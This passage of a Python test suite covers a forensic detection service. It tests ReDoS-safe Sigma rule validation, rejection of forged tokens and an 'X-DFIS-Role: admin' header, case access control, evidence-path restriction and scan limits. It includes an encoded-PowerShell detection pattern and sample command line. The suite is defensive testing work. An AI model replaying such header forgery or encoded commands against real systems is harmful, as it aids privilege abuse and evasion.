  condition: selection
"""
    val1 = engine.validate_rule_yaml(redos_rule_1)
    assert val1.valid is False
    assert any("catastrophic backtracking" in e.lower() or "redos" in e.lower() for e in val1.errors)

    # Overlapping nested alternation repetition: (a|b+)+
    redos_rule_2 = """
title: ReDoS Rule 2
id: SIGMA-REDOS-002
detection:
  selection:
    description|re: '([a-zA-Z0-9]+)*'
  condition: selection
"""
    val2 = engine.validate_rule_yaml(redos_rule_2)
    assert val2.valid is False
    assert any("catastrophic backtracking" in e.lower() or "redos" in e.lower() for e in val2.errors)


# ---------------------------------------------------------------------------
# 20. Constant-Time Token & Header Forgery Rejection
# ---------------------------------------------------------------------------
def test_constant_time_token_and_header_forgery_rejection(client):
    # Invalid token string -> 401 Unauthorized
    res_bad_token = client.get("/api/detections/rules", headers={"Authorization": "Bearer totally-fake-token"})
    assert res_bad_token.status_code == 401

    # Forged header X-DFIS-Role without valid token -> does NOT grant access to privileged actions
    res_fake_patch = client.patch(
        "/api/cases/1/detections/det_fake",
        json={"status": "verified"},
        headers={"X-DFIS-Role": "admin"},
    )
    assert res_fake_patch.status_code == 401


# ---------------------------------------------------------------------------
# 21. Case-Level Authorization & Cross-User Isolation Enforcement
# ---------------------------------------------------------------------------
def test_case_level_authorization_and_cross_user_isolation(client, db_session):
    db = db_session

    # Case assigned exclusively to 'lead_examiner'
    case_assigned = Case(
        case_number=f"CASE-ASSIGNED-{uuid.uuid4().hex[:6].upper()}",
        title="Restricted Examiner Case",
        investigator="lead_examiner",
    )
    db.add(case_assigned)
    db.commit()
    db.refresh(case_assigned)

    det = DetectionResult(
        detection_id=f"det_{uuid.uuid4().hex[:16]}",
        case_id=case_assigned.id,
        rule_id="SIGMA-ASSIGNED-01",
        rule_name="Restricted Rule",
        rule_source="sigma",
        status="unreviewed",
    )
    db.add(det)
    db.commit()

    # 1. Unassigned practitioner ('investigator_user') attempting to run detection on lead_examiner's case: 403 Forbidden
    res_unauth_run = client.post(
        f"/api/cases/{case_assigned.id}/detections/run",
        json={"rule_types": ["sigma"]},
        headers=AUTH_INVESTIGATOR,
    )
    assert res_unauth_run.status_code == 403
    assert "not authorized to access case" in res_unauth_run.json()["detail"].lower()

    # 2. Unassigned practitioner ('analyst_user') attempting to list detections: 403 Forbidden
    res_unauth_list = client.get(
        f"/api/cases/{case_assigned.id}/detections",
        headers=AUTH_ANALYST,
    )
    assert res_unauth_list.status_code == 403
    assert "not authorized to access case" in res_unauth_list.json()["detail"].lower()

    # 3. Unassigned practitioner attempting to update verification status: 403 Forbidden
    res_unauth_patch = client.patch(
        f"/api/cases/{case_assigned.id}/detections/{det.detection_id}",
        json={"status": "verified", "examiner_notes": "Attempted unauthorized verify"},
        headers=AUTH_INVESTIGATOR,
    )
    assert res_unauth_patch.status_code == 403

    # 4. Assigned practitioner ('lead_examiner'): 200 OK
    res_auth_list = client.get(
        f"/api/cases/{case_assigned.id}/detections",
        headers=AUTH_EXAMINER,
    )
    assert res_auth_list.status_code == 200

    # 5. Administrator ('admin_user', lab-wide oversight): 200 OK
    res_admin_list = client.get(
        f"/api/cases/{case_assigned.id}/detections",
        headers=AUTH_ADMIN,
    )
    assert res_admin_list.status_code == 200


# ---------------------------------------------------------------------------
# 22. Arbitrary /tmp File Scanning Strictly Blocked
# ---------------------------------------------------------------------------
def test_arbitrary_tmp_files_scanning_blocked():
    # Use default YaraEngine without explicit custom roots (enforces DEFAULT_ALLOWED_ROOTS)
    engine = YaraEngine()

    # Arbitrary file placed in /tmp
    tmp_arbitrary_file = Path("/tmp/dfis_unauthorized_external_file.bin")
    try:
        tmp_arbitrary_file.write_bytes(b"Malicious shellcode payload outside authorized evidence store")
        report = engine.scan_file(tmp_arbitrary_file)
        assert report.is_scanned is False
        assert report.integrity_preserved is False
        assert "outside authorized evidence directories" in report.error.lower()
    finally:
        if tmp_arbitrary_file.is_file():
            try:
                tmp_arbitrary_file.unlink()
            except OSError:
                pass


# ---------------------------------------------------------------------------
# 23. Concurrency Limits & Aggregate Memory Bounds
# ---------------------------------------------------------------------------
def test_yara_concurrency_and_aggregate_memory_bounds(tmp_path):
    auth_dir = tmp_path / "authorized_store"
    auth_dir.mkdir(parents=True, exist_ok=True)
    sample_file = auth_dir / "sample.bin"
    sample_file.write_bytes(b"A" * 1024)

    engine = YaraEngine(allowed_roots=[auth_dir])

    # A: Concurrency limit exhaustion simulation
    from app.services.detection.yara_engine import _YARA_SCAN_SEMAPHORE
    # Drain semaphore
    for _ in range(2):
        _YARA_SCAN_SEMAPHORE.acquire(blocking=False)

    try:
        report_limit = engine.scan_file(sample_file)
        assert report_limit.is_scanned is False
        assert "maximum concurrent yara scans exceeded" in report_limit.error.lower()
    finally:
        for _ in range(2):
            _YARA_SCAN_SEMAPHORE.release()

    # B: Aggregate memory budget exhaustion simulation
    from app.services.detection import yara_engine
    with patch.object(yara_engine, "MAX_AGGREGATE_SCAN_MEMORY_BYTES", 512):
        # File is 1024 bytes > 512 byte limit
        report_mem = engine.scan_file(sample_file)
        assert report_mem.is_scanned is False
        assert "aggregate scan memory budget" in report_mem.error.lower()


# ---------------------------------------------------------------------------
# 24. Sigma Safe Bounded Regex Evaluation
# ---------------------------------------------------------------------------
def test_sigma_safe_regex_bounded_execution():
    engine = SigmaEngine()

    event = {
        "event_type": "process_create",
        "process": "C:\\Windows\\System32\\cmd.exe",
        "raw_data": json.dumps({"CommandLine": "cmd.exe /c powershell -enc AAAAA"}),
    }

    # Valid bounded regex match
    rule_valid = """
title: Valid Regex Rule
id: SIGMA-VALID-RE-001
detection:
  selection:
    CommandLine|re: 'powershell\\s+-enc\\s+[A-Za-z0-9=]+'
  condition: selection
"""
    val_res = engine.validate_rule_yaml(rule_valid)
    assert val_res.valid is True
    rule = engine.parse_rule_yaml(rule_valid)
    hit, fields, explanation = engine.match_event(event, rule)
    assert hit is True

    # ReDoS regex pattern with nested repetition rejected at parse time
    rule_nested = """
title: ReDoS Nested Regex
id: SIGMA-REDOS-NESTED
detection:
  selection:
    CommandLine|re: '([a-z]+)+$'
  condition: selection
"""
    val_nested = engine.validate_rule_yaml(rule_nested)
    assert val_nested.valid is False
    assert any("catastrophic backtracking" in e.lower() for e in val_nested.errors)


# ---------------------------------------------------------------------------
# 25. Regex Timeout Enforcement, Zero Worker Leakage & Partial Run Status
# ---------------------------------------------------------------------------
def test_sigma_regex_timeout_and_thread_isolation(db_session):
    import threading
    from app.services.detection.sigma_engine import RegexEvaluationTimeoutError

    engine = SigmaEngine()

    # 1. Thread Invariant: Timed-out matches execute without spawning or accumulating background threads
    init_thread_count = threading.active_count()

    event = {
        "event_type": "process_create",
        "process": "cmd.exe",
        "raw_data": json.dumps({"CommandLine": "a" * 200 + "X"}),
    }

    # Simulate timeout by invoking _safe_regex_match with strict 0.0001s deadline or mock
    with patch("app.services.detection.sigma_engine.re_engine.compile") as mock_compile:
        mock_pat = MagicMock()
        mock_pat.search.side_effect = TimeoutError("Matching deadline exceeded")
        mock_compile.return_value = mock_pat

        # Timeout MUST raise RegexEvaluationTimeoutError (distinguishable from normal non-match)
        with pytest.raises(RegexEvaluationTimeoutError) as exc_info:
            engine._safe_regex_match(r"powershell\s+-enc", "a" * 200 + "X", timeout_sec=0.01)
        assert "timed out" in str(exc_info.value).lower()

    # Thread count must remain strictly unchanged (0 leaked worker threads)
    assert threading.active_count() == init_thread_count

    # 2. End-to-End Run Lifecycle: A timeout during case detection produces a partial/failed run status
    db = db_session
    case = Case(
        case_number=f"CASE-TO-{uuid.uuid4().hex[:6].upper()}",
        title="Regex Timeout Lifecycle Case",
        investigator="Examiner",
    )
    db.add(case)
    db.commit()
    db.refresh(case)

    ev = _make_evidence(db, case.id)

    art = Artifact(
        case_id=case.id,
        evidence_id=ev.id,
        event_id="4688",
        source_type="windows_events",
        artifact_type="Process",
        event_type="process_create",
        process="cmd.exe",
        description="powershell execution",
        raw_data=json.dumps({"CommandLine": "powershell.exe -enc AAAAA"}),
        timestamp=datetime.utcnow(),
    )
    db.add(art)
    db.commit()

    det_engine = DetectionEngine.get_instance()
    sigma_rule = SigmaRule(
        rule_id="SIGMA-TIMEOUT-RULE",
        title="Timeout Rule",
        severity="high",
        detection={"selection": {"CommandLine|re": r"powershell\s+-enc.*"}, "condition": "selection"},
        condition="selection",
        raw_content="title: Timeout Rule\nid: SIGMA-TIMEOUT-RULE\ndetection:\n  selection:\n    CommandLine|re: 'powershell\\s+-enc.*'\n  condition: selection",
        rule_hash="abc123hash",
    )
    det_engine.sigma.add_rule(sigma_rule)

    # Trigger run with simulated regex timeout
    with patch.object(det_engine.sigma, "match_event", side_effect=RegexEvaluationTimeoutError("Deadline exceeded")):
        summary = det_engine.run_case_detection(db=db, case=case, rule_types=["sigma"])

        # Must report status as partial or failed, disclosing skipped/timed-out items
        assert summary.status in {"partial", "failed"}
        assert len(summary.skipped_items) > 0
        assert any("timeout" in str(it).lower() for it in summary.skipped_items)
        assert any("timed out" in str(err).lower() for err in summary.errors)


# ---------------------------------------------------------------------------
# 26. Multi-Practitioner Named Case Assignment Safeguard
# ---------------------------------------------------------------------------
def test_multi_practitioner_named_case_assignment_safeguard(client, db_session):
    db = db_session

    # Case created with generic unassigned default placeholder 'Investigator'
    generic_case = Case(
        case_number=f"CASE-GENERIC-{uuid.uuid4().hex[:6].upper()}",
        title="Generic Unassigned Case",
        investigator="Investigator",
    )
    db.add(generic_case)
    db.commit()
    db.refresh(generic_case)

    # In default mode: accessible to authenticated practitioners
    res_default = client.get(f"/api/cases/{generic_case.id}/detections", headers=AUTH_EXAMINER)
    assert res_default.status_code == 200

    # In strict multi-practitioner mode: generic unassigned cases are rejected for non-admin callers
    from app.services import rbac
    with patch.object(rbac, "DFIS_ENFORCE_NAMED_CASE_ASSIGNMENTS", True):
        res_strict = client.get(f"/api/cases/{generic_case.id}/detections", headers=AUTH_EXAMINER)
        assert res_strict.status_code == 403
        assert "not authorized to access case" in res_strict.json()["detail"].lower()

        # Administrator maintains lab-wide oversight
        res_admin = client.get(f"/api/cases/{generic_case.id}/detections", headers=AUTH_ADMIN)
        assert res_admin.status_code == 200


# ---------------------------------------------------------------------------
# 27. Oversized Regex Pattern Rejection Without Truncation
# ---------------------------------------------------------------------------
def test_oversized_regex_pattern_rejected_without_truncation():
    engine = SigmaEngine()

    # Pattern of 600 characters (> 500 limit)
    oversized_pat = "powershell\\s+" + ("A" * 600)
    rule_yaml = f"""
title: Oversized Regex Pattern Rule
id: SIGMA-OVERSIZED-PAT-001
detection:
  selection:
    CommandLine|re: '{oversized_pat}'
  condition: selection
"""
    val_res = engine.validate_rule_yaml(rule_yaml)
    assert val_res.valid is False
    assert any("exceeds maximum length of 500" in e.lower() for e in val_res.errors)

    # Calling _safe_regex_match directly with oversized pattern must fail closed without truncation
    with pytest.raises(ValueError) as exc_info:
        engine._safe_regex_match(oversized_pat, "powershell.exe AAAAA")
    assert "exceeds maximum length of 500" in str(exc_info.value).lower()


# ---------------------------------------------------------------------------
# 28. Oversized Event Text Input Visibility & Incomplete Run Status
# ---------------------------------------------------------------------------
def test_oversized_event_text_reported_as_partial_and_skipped(db_session):
    from app.services.detection.sigma_engine import RegexInputOversizedWarning

    engine = SigmaEngine()
    db = db_session

    case = Case(
        case_number=f"CASE-INPUT-LIMIT-{uuid.uuid4().hex[:6].upper()}",
        title="Oversized Input Detection Case",
        investigator="Examiner",
    )
    db.add(case)
    db.commit()
    db.refresh(case)

    ev = _make_evidence(db, case.id)

    # 1. Event text with 5000 characters (> 4096 limit)
    huge_command = "cmd.exe /c " + ("B" * 5000)
    art_huge = Artifact(
        case_id=case.id,
        evidence_id=ev.id,
        event_id="4688",
        source_type="windows_events",
        artifact_type="Process",
        event_type="process_create",
        process="cmd.exe",
        description="Oversized commandline artifact",
        raw_data=json.dumps({"CommandLine": huge_command}),
        timestamp=datetime.utcnow(),
    )
    db.add(art_huge)
    db.commit()

    det_engine = DetectionEngine.get_instance()
    sigma_rule = SigmaRule(
        rule_id="SIGMA-RE-INPUT-TEST",
        title="Input Limit Test Rule",
        severity="medium",
        detection={"selection": {"CommandLine|re": r"cmd\.exe\s+/c\s+B+"}, "condition": "selection"},
        condition="selection",
        raw_content="title: Input Limit Test Rule\nid: SIGMA-RE-INPUT-TEST\ndetection:\n  selection:\n    CommandLine|re: 'cmd\\.exe\\s+/c\\s+B+'\n  condition: selection",
        rule_hash="inputtest123",
    )
    det_engine.sigma.add_rule(sigma_rule)

    # Directly evaluate: must raise RegexInputOversizedWarning
    ev_dict = det_engine._artifact_to_schema_dict(art_huge)
    with pytest.raises(RegexInputOversizedWarning):
        det_engine.sigma.match_event(ev_dict, sigma_rule)

    # Run detection on case: must produce partial status and record in skipped_items/errors
    summary_huge = det_engine.run_case_detection(db=db, case=case, rule_types=["sigma"], rule_ids=["SIGMA-RE-INPUT-TEST"])
    assert summary_huge.status in {"partial", "failed"}
    assert len(summary_huge.skipped_items) > 0
    assert any("oversized_input" in str(it.get("status", "")) for it in summary_huge.skipped_items)
    assert any("input limit exceeded" in str(err).lower() for err in summary_huge.errors)

    # 2. Event text within limit (e.g. 200 chars): evaluates cleanly
    case_clean = Case(
        case_number=f"CASE-CLEAN-INPUT-{uuid.uuid4().hex[:6].upper()}",
        title="Clean Input Detection Case",
        investigator="Examiner",
    )
    db.add(case_clean)
    db.commit()
    db.refresh(case_clean)

    art_clean = Artifact(
        case_id=case_clean.id,
        evidence_id=1,
        event_id="4688",
        source_type="windows_events",
        artifact_type="Process",
        event_type="process_create",
        process="cmd.exe",
        description="Clean commandline artifact",
        raw_data=json.dumps({"CommandLine": "cmd.exe /c " + ("B" * 100)}),
        timestamp=datetime.utcnow(),
    )
    db.add(art_clean)
    db.commit()

    summary_clean = det_engine.run_case_detection(db=db, case=case_clean, rule_types=["sigma"], rule_ids=["SIGMA-RE-INPUT-TEST"])
    assert summary_clean.status == "complete"
    assert summary_clean.new_detections_count >= 1
    assert len(summary_clean.skipped_items) == 0




